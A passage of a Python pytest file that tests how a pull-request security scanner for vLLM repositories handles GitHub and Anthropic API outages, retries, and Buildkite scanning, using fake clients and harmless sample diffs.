    monkeypatch.setattr(adapter, "_request", lambda *a, **kw: (status, body))
    with pytest.raises(GitHubTransientError, match=f"HTTP {status}"):
        adapter.read_compare_diff("vllm-project/vllm", base_sha="base1", head_sha="head1")


@pytest.mark.parametrize(
    ("status", "body"),
    [
        (404, b'{"message": "Not Found"}'),
        (406, b'{"message": "Sorry, the diff exceeded the maximum number of files"}'),
        (403, b'{"message": "Resource not accessible by integration"}'),
    ],
)
def test_http_github_read_compare_diff_returns_none_on_permanent_non_200(
    monkeypatch: pytest.MonkeyPatch, status: int, body: bytes
) -> None:
    adapter = HttpGitHubSecurityAdapter(token="test-token")
    monkeypatch.setattr(adapter, "_request", lambda *a, **kw: (status, body))
    assert (
        adapter.read_compare_diff("vllm-project/vllm", base_sha="base1", head_sha="head1")
        is None
    )


def test_http_github_request_raises_transient_on_network_or_timeout(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from urllib.error import URLError

    adapter = HttpGitHubSecurityAdapter(token="test-token")

    def boom(*_args: object, **_kwargs: object) -> object:
        raise URLError("error connecting to api.github.com")

    monkeypatch.setattr("alerting.pr_security.urlopen", boom)
    with pytest.raises(GitHubTransientError, match="error connecting to api.github.com"):
        adapter.read_compare_diff("vllm-project/vllm", base_sha="base1", head_sha="head1")

    def timed_out(*_args: object, **_kwargs: object) -> object:
        raise TimeoutError("TLS handshake timeout")

    monkeypatch.setattr("alerting.pr_security.urlopen", timed_out)
    with pytest.raises(GitHubTransientError, match="TLS handshake timeout"):
        adapter.read_compare_diff("vllm-project/vllm", base_sha="base1", head_sha="head1")


def test_github_transient_diff_error_holds_heads_circuit_breaks_and_retries_next_tick() -> None:
    pr1 = _pr(
        number=71195,
        head_sha="9fec2767",
        author="whx-sjtu",
        author_association="CONTRIBUTOR",
        changed_files=("vllm/distributed/kv_transfer/kv_connector/v1/mooncake/mooncake_connector.py",),
        updated_at=T0,
    )
    pr2 = _pr(
        number=71196,
        head_sha="406809c4",
        author="whx-sjtu",
        author_association="CONTRIBUTOR",
        changed_files=("docs/features/mooncake_connector_usage.md",),
        updated_at=T0 + timedelta(seconds=2),
    )
    vime_pr = _pr(
        repo="vllm-project/vime",
        number=620,
        head_sha="vime1234",
        author="whx-sjtu",
        author_association="CONTRIBUTOR",
        changed_files=("README.md",),
        updated_at=T0 + timedelta(seconds=4),
    )

    class FlakyDiffGitHub(FakeGitHub):
        def __init__(self) -> None:
            super().__init__(
                prs_by_repo={
                    "vllm-project/vllm": [pr1, pr2],
                    "vllm-project/vime": [vime_pr],
                },
                diffs={
                    ("vllm-project/vllm", pr1.base_sha, pr1.head_sha): "+tail = 0\n",
                    ("vllm-project/vllm", pr2.base_sha, pr2.head_sha): "+canonical_kv = True\n",
                    ("vllm-project/vime", vime_pr.base_sha, vime_pr.head_sha): "+ok\n",
                },
            )
            self.fail_diff = True
            self.fail_list_repos: set[str] = set()
            self.diff_calls = 0
            self.list_calls: list[str] = []

        def list_updated_prs(
            self, repo: str, *, since: datetime
        ) -> list[PullRequestSnapshot]:
            self.list_calls.append(repo)
            if repo in self.fail_list_repos:
                raise GitHubTransientError("error connecting to api.github.com")
            return super().list_updated_prs(repo, since=since)

        def read_compare_diff(
            self, repo: str, *, base_sha: str, head_sha: str
        ) -> str | None:
            self.diff_calls += 1
            if self.fail_diff:
                raise GitHubTransientError("HTTP 502 Bad Gateway")
            return super().read_compare_diff(repo, base_sha=base_sha, head_sha=head_sha)

    gh = FlakyDiffGitHub()
    gh.fail_list_repos.add("vllm-project/vime")
    active_bk_build = BuildkiteBuildSnapshot(
        pipeline_slug="ci",
        build_number=107999,
        web_url="https://buildkite.com/vllm/ci/builds/107999",
        state="running",
        commit_sha="eeee5555",
        branch="main",
        pull_request_repo=None,
        pull_request_number=None,
        is_fork_pr=False,
        creator_trusted=True,
        created_at=T0,
    )
    bk = FakeBuildkite(builds_by_pipeline={"ci": [active_bk_build]})
    store = MemoryPRSecurityStore()
    outbox = InMemoryOutboxStore()
    clock = FixedClock(T0)
    judge = FakeJudge([])

    scanner = PRSecurityScanner(
        github=gh,
        buildkite=bk,
        judge=judge,
        store=store,
        outbox=outbox,
        clock=clock,
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(
            WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),
            WatchedRepo("vllm-project/vime", RepoCapability.ALERT_ONLY),
        ),
        watched_pipelines=("ci",),
    )

    # Tick 1: transient GitHub diff error on repo 1 -> holds repo 1's heads,
    # skips querying repo 2 (even though repo 2 would also fail), emits no Slack
    # alerts, does not advance cursors, records GitHub as the outage source, and
    # STILL runs Buildkite scanning (observable via builds_seen == 1).
    s1 = scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert s1.prs_held_on_outage == 2
    assert s1.outage_sources == ("GitHub",)
    assert s1.outage_error == "HTTP 502 Bad Gateway"
    assert s1.builds_seen == 1
    assert s1.needs_review == 0
    assert s1.confirmed_attacks == 0
    assert gh.diff_calls == 1
    assert gh.list_calls == ["vllm-project/vllm"]
    assert store.get_head("vllm-project/vllm", 71195, "9fec2767") is None
    assert store.get_head("vllm-project/vllm", 71196, "406809c4") is None
    assert outbox.records() == []
    assert store.get_cursor("github:vllm-project/vllm") == T0 - timedelta(minutes=30)
    assert store.get_cursor("github:vllm-project/vime") is None

    # Tick 2: GitHub recovers -> all 3 contributor non-CI heads are cleanly skipped as benign.
    gh.fail_diff = False
    gh.fail_list_repos.clear()
    t1 = T0 + timedelta(minutes=2)
    clock.current = t1
    s2 = scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=t1))
    assert s2.prs_held_on_outage == 0
    assert s2.outage_sources == ()
    assert s2.outage_error is None
    assert s2.prs_skipped == 3
    assert s2.builds_seen == 1
    assert s2.needs_review == 0
    assert outbox.records() == []
    rec1 = store.get_head("vllm-project/vllm", 71195, "9fec2767")
    rec2 = store.get_head("vllm-project/vllm", 71196, "406809c4")
    rec3 = store.get_head("vllm-project/vime", 620, "vime1234")
    assert rec1 is not None and rec1.verdict is PRSecurityVerdict.BENIGN
    assert rec2 is not None and rec2.verdict is PRSecurityVerdict.BENIGN
    assert rec3 is not None and rec3.verdict is PRSecurityVerdict.BENIGN
    assert store.get_cursor("github:vllm-project/vllm") == T0 + timedelta(seconds=2)
    assert store.get_cursor("github:vllm-project/vime") == T0 + timedelta(seconds=4)


def test_github_list_prs_outage_still_runs_buildkite_and_runtime_names_github_not_anthropic(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from alerting.postgres import build_pr_security_runtime
    from alerting.pr_security import ScanSummary

    # 1. Persistent GitHub outage during list_updated_prs still reaches Buildkite.
    class DownListGitHub(FakeGitHub):
        def list_updated_prs(self, repo: str, *, since: datetime) -> list[PullRequestSnapshot]:
            raise GitHubTransientError("dial tcp: i/o timeout")

    active_bk_build = BuildkiteBuildSnapshot(
        pipeline_slug="ci",
        build_number=108000,
        web_url="https://buildkite.com/vllm/ci/builds/108000",
        state="running",
        commit_sha="ffff6666",
        branch="main",
        pull_request_repo=None,
        pull_request_number=None,
        is_fork_pr=False,
        creator_trusted=True,
        created_at=T0,
    )
    scanner = PRSecurityScanner(
        github=DownListGitHub(),
        buildkite=FakeBuildkite(builds_by_pipeline={"ci": [active_bk_build]}),
        judge=FakeJudge([]),
        store=MemoryPRSecurityStore(),
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(T0),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=("ci",),
    )
    summary = scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert summary.builds_seen == 1
    assert summary.outage_sources == ("GitHub",)
    assert summary.outage_error == "dial tcp: i/o timeout"

    # 2. Production runtime handler names the actual outage source (GitHub vs Anthropic).
    class DummySlack:
        def post_message(self, destination: str, payload: dict[str, object]) -> object:
            raise AssertionError("not called")

    runtime = build_pr_security_runtime(
        database_url="postgresql://unused",
        github_token="ghp_test",
        buildkite_token="bk_test",
        anthropic_api_key="sk_test",
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        slack=DummySlack(),  # type: ignore[arg-type]
        clock=FixedClock(T0),
    )
    handler = runtime._handlers[PR_SECURITY_COMMAND_TYPE]
    monkeypatch.setattr(
        PRSecurityScanner,
        "handle_command",
        lambda self, cmd: ScanSummary(
            prs_held_on_outage=2,
            outage_sources=("GitHub",),
            outage_error="HTTP 502 Bad Gateway",
        ),
    )
    with pytest.raises(RuntimeError, match=r"GitHub outage held 2 PR head\(s\) for retry: HTTP 502 Bad Gateway"):
        handler(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))

    monkeypatch.setattr(
        PRSecurityScanner,
        "handle_command",
        lambda self, cmd: ScanSummary(
            prs_held_on_outage=1,
            outage_sources=("Anthropic",),
            outage_error="HTTP 503",
        ),
    )
    with pytest.raises(RuntimeError, match=r"Anthropic outage held 1 PR head\(s\) for retry: HTTP 503"):
        handler(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
